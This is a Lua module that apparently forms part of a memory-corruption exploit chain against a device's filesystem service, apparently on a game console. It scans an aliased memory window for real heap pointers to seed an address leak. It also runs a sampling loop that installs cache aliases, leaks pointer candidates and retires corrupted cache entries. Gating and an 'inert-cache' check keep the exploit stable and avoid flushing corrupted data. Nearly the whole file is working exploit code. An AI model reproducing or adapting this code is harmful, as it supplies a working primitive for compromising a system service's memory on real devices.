-- s2_seed.lua -- find a real FS address inside the alias window.
--
-- The leak needs one real pointer into FS's native pool before it can install
-- an address header and scan. It historically got that from a value that
-- changed when a neighbour storage was freed, which only works when the freed
-- extent happens to land inside the candidate's 2 MiB window. When it does not,
-- the attempt ends with zero candidates.
--
-- The window is FS memory, so it contains real addresses even when nothing was
-- freed. A value is only used when a structural neighbour confirms it: either
-- the 56-byte zero tail of a free chunk, or a canonical pointer immediately
-- after it. A lone coincidental value is never returned.

local P = require("s2_prim")

local GUARD = nil
pcall(function() GUARD = require("s2_guard") end)

local M = {}

local str_sub   = string.sub
local str_format = string.format
local str_rep   = string.rep
local ZERO_56   = str_rep("\0", 56)

local MIN_POINTER = 0x100000000
local MAX_POINTER = 549755813888      -- 2^39

-- Strict: usable as an address-header target (16 KiB aligned, not a round
-- constant).
local function canonical(v)
    return v >= MIN_POINTER and v < MAX_POINTER and (v % 0x4000) == 0 and
           (v % 0x1000000) ~= 0
end

-- Loose: looks like a pointer stored in the same structure.
local function plausible(v)
    return v >= MIN_POINTER and v < MAX_POINTER and (v % 8) == 0
end

-- Scan the window at 8-byte stride. Returned records are shaped like the
-- leak's own pointer candidates so they can be appended to the same list.
function M.window_links(rt, buf_addr, limit, control_size)
    local start = (control_size or 0x4000)
    if not limit or limit <= start then return {} end
    local text = rt.rd(buf_addr, limit)
    local n = #text
    local out = {}
    local off = start
    while (off + 0x40) <= n do
        local v = P.u64(text, off)
        if canonical(v) then
            local nxt = P.u64(text, off + 8)
            local tail = (str_sub(text, off + 9, off + 64) == ZERO_56)
            if tail or plausible(nxt) then
                out[#out + 1] = {
                    offset        = off,
                    target        = v,
                    previous      = nxt,
                    extent        = 0,
                    round         = 0,
                    neighbor      = "window",
                    changedLink   = true,
                    changedHeader = 8,
                    zeroTail      = tail,
                    strength      = 3
                }
            end
        end
        off = off + 8
    end
    return out
end

-- A real pool is 32 MiB and pointers inside it cluster. Keep only values that
-- have at least one peer within that span, so an isolated coincidental value is
-- never used as a seed.
local function clustered(out)
    local n = #out
    if n > 64 then n = 64 end
    local keep = {}
    for i = 1, n do
        local target = out[i].target
        local peers = 0
        for j = 1, n do
            local d = out[j].target - target
            if d < 0 then d = -d end
            if d < 0x2000000 then peers = peers + 1 end
        end
        if peers >= 2 then keep[#keep + 1] = out[i] end
    end
    return keep
end

-- Cache-entry-shaped records in the window: [offset, 0x4000, flags, ..., address, 0x4000].
-- The address field is a real arena pointer even when nothing was freed, so it
-- is a deterministic seed for the metadata scan when the neighbour leak finds
-- nothing. Records are 0x30 bytes in the cache table, so scan at 8-byte stride.
function M.cache_entry_links(rt, buf_addr, limit, control_size)
    if not limit or limit <= 0x30 then return {} end
    local text = rt.rd(buf_addr, limit)
    local n = #text
    local out = {}
    local off = 0
    while (off + 0x30) <= n do
        if P.u64(text, off + 8) == 0x4000 and P.u64(text, off + 0x28) == 0x4000 then
            local v = P.u64(text, off + 0x20)
            if canonical(v) then
                out[#out + 1] = {
                    offset        = off,
                    target        = v,
                    previous      = 0,
                    extent        = 0,
                    round         = 0,
                    neighbor      = "cache-entry",
                    changedLink   = true,
                    changedHeader = 8,
                    zeroTail      = false,
                    strength      = 3
                }
            end
        end
        off = off + 8
    end
    return out
end

-- Broad fallback: canonical pointers at block starts (0x4000 stride) in the
-- window, kept only when clustered within the 32 MiB pool. Free-list links
-- live at block starts; save-data values at arbitrary offsets are skipped so
-- a data value can never become the seed (a non-arena seed faults the 5 MiB
-- scan).
function M.window_canon_links(rt, buf_addr, limit, control_size)
    if not limit or limit <= (control_size or 0x4000) then return {} end
    local text = rt.rd(buf_addr, limit)
    local n = #text
    local out = {}
    local off = 0
    while (off + 8) <= n do
        local v = P.u64(text, off)
        if canonical(v) then
            out[#out + 1] = {
                offset        = off,
                target        = v,
                previous      = 0,
                extent        = 0,
                round         = 0,
                neighbor      = "window-canon",
                changedLink   = true,
                changedHeader = 8,
                zeroTail      = false,
                strength      = 3
            }
        end
        off = off + 0x4000
    end
    return out
end

-- Report how many usable addresses the window holds. They are appended to the
-- candidate list only when it has none yet, so successful diffs are untouched.
-- Returns (found, added).
function M.augment(rt, buf_addr, limit, control_size, candidates)
    if not limit or limit <= (control_size or 0x4000) then return 0, 0 end
    local out = M.window_links(rt, buf_addr, limit, control_size)
    local found = #out
    local added = 0
    if #candidates == 0 and found == 0 then
        out = M.cache_entry_links(rt, buf_addr, limit, control_size)
        if #out == 0 then
            out = M.window_canon_links(rt, buf_addr, limit, control_size)
        end
        found = #out
        if found > 0 then
            table.sort(out, function(a, b) return a.offset < b.offset end)
            added = math.min(#out, 6)
            for i = 1, added do candidates[#candidates + 1] = out[i] end
        end
        return found, added
    end
    if #candidates == 0 and found > 0 then
        out = clustered(out)
        table.sort(out, function(a, b)
            if a.zeroTail ~= b.zeroTail then return a.zeroTail end
            return a.offset < b.offset
        end)
        added = math.min(#out, 6)
        for i = 1, added do candidates[#candidates + 1] = out[i] end
    end
    return found, added
end

-- ---------------------------------------------------------------------------
-- Sampling loop
-- ---------------------------------------------------------------------------
--
-- One canary-qualified campaign gets up to SURVEY_TOTAL alias+leak samples. A
-- sample with no pointer is retired with a verified invalidation, so no live
-- alias is left behind, and the canary flip is never re-rolled.
--
-- Every gate fails closed. The loop stops (and cleanup takes over) on: an
-- unsettled allocator, an unhealthy canary or primary storage, a baseline that
-- never qualified, a retire that could not be proven, or a write that reached
-- the alias while the canary was unhealthy. It never invalidates an entry that
-- took an IStorage::Write: invalidating a dirty entry could flush corrupted
-- bytes to the backing storage.

local SURVEY_TOTAL = 6      -- samples per canary-qualified attempt

-- No rt pointer may live here: free_tracked_allocs frees everything an
-- attempt allocated, so a cached buffer would be use-after-free next time.
local survey = { index = 0, alias_fail_run = 0, prime = nil }

function M.survey_reset()
    survey.index = 0
    survey.alias_fail_run = 0
    survey.prime = nil
end

-- Gate: the FS allocator must be quiescent before a wave installs a header.
local function settled(setup)
    if not setup.settle then return true end
    local st = setup.settle({pollLimit = 8})
    return st ~= nil and st.stable == true
end

-- Gate: prove FS still serves fresh requests after an attempt was retired. This
-- is the reference's qualify-fs-liveness probe: a brand-new session, a fresh
-- save-mount clone, and a root type + free-space query must all answer, with
-- every handle we opened released again. Only a run that passes this is allowed
-- to start another attempt.
function M.fs_liveness(rt, fs, log_fn)
    local function log(msg) if log_fn then log_fn(msg) end end
    local root = fs.open_fsp_session()
    if root == 0 then
        log("CLEANUP: FS liveness FAILED (session)")
        return false, "session"
    end
    local mount = fs.open_mount("save")
    if not mount then
        rt.close_handle(root)
        log("CLEANUP: FS liveness FAILED (mount)")
        return false, "mount"
    end
    local t  = fs.ipc_get_entry_type(mount.handle, "/")
    local sp = fs.ipc_free_space(mount.handle, "/")
    rt.close_handle(mount.handle)
    rt.close_handle(root)
    local ok = (t.transport == 0 and t.result == 0 and t.type == 0)
        and (sp.transport == 0 and sp.error == 0 and sp.bytes and sp.bytes > 0)
    if not ok then
        log(str_format("CLEANUP: FS liveness FAILED (type=%s free=%s)",
            tostring(t.type), tostring(sp.bytes)))
        return false, "probe"
    end
    log(str_format("CLEANUP: FS liveness OK type=%d free=%s",
        t.type, tostring(sp.bytes)))
    return true
end

-- Gate: canary still a file, primary storage still reads its prime at offset 0,
-- allocator settled. Any failure means stop rather than install another alias.
local function healthy(rt, fs, setup, config, alias_res, vbuf)
    local h = fs.ipc_get_entry_type(setup.handles.savedHandle, setup.canaryPath)
    if not (h.transport == 0 and h.result == 0 and h.type == 1) then
        return false, "canary"
    end
    local prime = (alias_res and alias_res.primeHex) or survey.prime
    if prime and #prime == 32 then
        rt.memset(vbuf, 0xA5, 16)
        local r = fs.ipc_storage_read(setup.handles.storageHandle, 0, 16, vbuf)
        if r.error ~= 0 or P.hex(rt.rd(vbuf, 16)) ~= prime then
            return false, "storage"
        end
    end
    if not settled(setup) then return false, "unsettled" end
    return true
end

-- The alias is gone only if the candidate reads the same bytes as the primary
-- storage at the alias offset. Two failed reads compare as "" == "", so a read
-- error is a failure, not a match.
local function alias_gone(rt, fs, setup, config, handle, vbuf)
    rt.memset(vbuf, 0xA5, 0x40)
    local a = fs.ipc_storage_read(handle, config.ALIAS_OFFSET, 0x40, vbuf)
    if a.error ~= 0 then return false end
    local candidate = rt.rd(vbuf, 0x40)
    rt.memset(vbuf, 0xA5, 0x40)
    local b = fs.ipc_storage_read(setup.handles.storageHandle, config.ALIAS_OFFSET, 0x40, vbuf)
    if b.error ~= 0 then return false end
    return rt.rd(vbuf, 0x40) == candidate
end

-- ---------------------------------------------------------------------------
-- Dirty-endpoint lock and inert-cache proof
-- ---------------------------------------------------------------------------
--
-- Every IStorage::Write through the candidate marks its cache entry dirty. The
-- corruption changes the entry's *address*, so a flush would write whatever is
-- at that address into the backing storage. Invalidate is therefore refused
-- unless the cache's flush loop has been proven inert.
--
-- FS's finalizer (fs.elf 0x2921bf420) walks `count` entries of 0x90 at
-- `array` and returns immediately when count < 1, so a count of 0 makes the
-- whole array inert no matter what the entries contain. Promotion writes that
-- count 0 and this proof reads it back through the retained channel.

local dirty_seen, dirty_inert = false, false

function M.mark_dirty()
    dirty_seen = true
end

function M.allow_dirty_invalidate()
    dirty_inert = true
end

function M.dirty_state()
    return dirty_seen, dirty_inert
end

-- Returns the invalidate result, or -0x5E when a dirty entry is not proven
-- inert. Every candidate invalidation goes through here so no call site can
-- skip the rule.
function M.invalidate_candidate(fs, handle, offset, size)
    if dirty_seen and not dirty_inert then return -0x5E end
    return fs.ipc_storage_invalidate(handle, offset, size)
end

-- Build the retire proof. `o.set(addr)` re-points the retained data descriptor,
-- `o.read(off, len)` reads through it. Runs once now and returns the closure so
-- cleanup can re-prove the same state later.
function M.make_inert_check(o)
    local function run()
        o.set(o.owner)
        local ow = o.read(o.off, 0x78)
        if P.u32(ow, 0x58) ~= 0 then return false, "count" end
        if P.u64(ow, 0x50) ~= 0x5A0 then return false, "length" end
        if P.u64(ow, 0x48) ~= o.array then return false, "array" end
        o.set(o.array)
        local d = o.read(o.entry, 0x30)
        if P.u64(d, 0) ~= o.off or P.u64(d, 8) ~= 0x4000 then
            return false, "descriptor"
        end
        dirty_inert = true
        return true, "count=0"
    end
    local ok_c, ok_v, why = pcall(run)
    if not ok_c then ok_v, why = false, tostring(ok_v) end
    if o.log then
        o.log(str_format("RETIRE-PROOF: inert=%s (%s)", tostring(ok_v), tostring(why)))
    end
    return run
end

-- Cleanup verdict: a retained endpoint that re-proves inert cannot flush, so
-- the console is safe to power off. It is never safe to retry in this process:
-- the count stays 0 and a second promotion would repopulate the array.
function M.retire_verdict(alias_res, promoted_ok, log_fn)
    if promoted_ok or not (alias_res and alias_res.retire_check) then
        return false, "no-proof"
    end
    local ok_c, ok_v, why = pcall(alias_res.retire_check)
    local inert = ok_c and ok_v == true
    if log_fn then
        log_fn(str_format("RETIRE: retained cache inert=%s (%s)",
            tostring(inert), tostring(ok_c and why or ok_v)))
    end
    return inert, why
end

-- One sample. Returns {done, cand, alias_res, rel_res, reason, unsafe}. `done`
-- means the attempt is finished; `cand > 0` means the candidate is live and
-- promotion should run; `unsafe` means cleanup must not claim the state is safe.
function M.survey_step(rt, fs, setup, config, campaign_state, log_fn,
                       should_stop, race, promote)
    local function log(msg) if log_fn then log_fn(msg) end end
    local function stop(reason, unsafe)
        log(str_format("SURVEY: stop (%s)", reason))
        return {done = true, reason = reason, unsafe = unsafe == true}
    end

    if should_stop and should_stop() then return stop("user-stop") end
    if survey.index >= SURVEY_TOTAL then return stop("samples-exhausted") end
    if GUARD and GUARD.writeRiskUnsafe(campaign_state) then return stop("write-risk", true) end
    if GUARD and GUARD.interfered(campaign_state) then
        return stop("allocator-interference")
    end

    -- No wave while FS is mid-allocation: give it one settle interval.
    if not settled(setup) then
        rt.wait_ms(40)
        if not settled(setup) then return stop("not-settled") end
    end
    local vbuf = rt.alloc_page(0x4000)
    local ok_h, why = healthy(rt, fs, setup, config, nil, vbuf)
    if not ok_h then return stop("unhealthy-before:" .. tostring(why), true) end

    survey.index = survey.index + 1
    local idx = survey.index

    local ar = race.prepare_and_install_alias(rt, fs, setup, config, campaign_state,
        log_fn, should_stop)
    if not ar or not ar.aliasInstalled then
        local reason = (ar and ar.failureReason) or "alias-install"
        if ar and ar.candidateCacheNeedsRetirement then
            -- A partial header may be resident; only cleanup's wave retire can
            -- remove it, so hand the candidate over instead of resampling.
            log(str_format("SURVEY %d: pointer 0 (alias %s)", idx, tostring(reason)))
            return {done = true, cand = 0, alias_res = ar, reason = reason}
        end
        local h = ar and ar.candidateHandle or 0
        if h ~= 0 then
            rt.close_handle(h)
            setup.handles.candidateHandle = 0
        end
        survey.alias_fail_run = survey.alias_fail_run + 1
        log(str_format("SURVEY %d: pointer 0 (alias %s)", idx, tostring(reason)))
        if survey.alias_fail_run >= 2 then
            return stop("alias-install-repeated", true)
        end
        return {done = false, cand = 0, reason = reason}
    end
    survey.alias_fail_run = 0
    survey.prime = ar.primeHex

    promote.prepare_release_neighbors(rt, fs, setup, config, ar, log_fn)
    local rel = promote.release_neighbors_and_find_pointers(rt, fs, setup, config, ar, log_fn)
    local cand = (rel and rel.pointerCandidates and #rel.pointerCandidates) or 0
    if cand > 0 then
        log(str_format("SURVEY %d: pointer %d", idx, cand))
        return {done = false, cand = cand, alias_res = ar, rel_res = rel}
    end

    local why0 = rel and rel.stopReason or "no-candidate"
    log(str_format("SURVEY %d: pointer 0 (%s)", idx, tostring(why0)))
    if why0 == "baseline-not-qualified" or why0 == "baseline-read-failed" then
        -- The alias geometry itself is wrong; another install would compound it.
        return {done = true, cand = 0, alias_res = ar, rel_res = rel,
                reason = why0, unsafe = true}
    end

    local ok_r = pcall(function()
        if M.invalidate_candidate(fs, ar.candidateHandle, 0,
                config.STORAGE_SIZE or 0x40000000) ~= 0 then
            error("invalidate")
        end
        if not alias_gone(rt, fs, setup, config, ar.candidateHandle, vbuf) then
            error("readback")
        end
    end)
    if not ok_r then
        log(str_format("SURVEY %d: retire unverified", idx))
        return {done = true, cand = 0, alias_res = ar, rel_res = rel,
                reason = "retire-unverified", unsafe = true}
    end
    rt.close_handle(ar.candidateHandle)
    setup.handles.candidateHandle = 0
    ar.candidateHandle = 0

    local ok_h2, why2 = healthy(rt, fs, setup, config, ar, vbuf)
    if not ok_h2 then return stop("unhealthy-after:" .. tostring(why2), true) end
    return {done = false, cand = 0, reason = "retired"}
end

return M
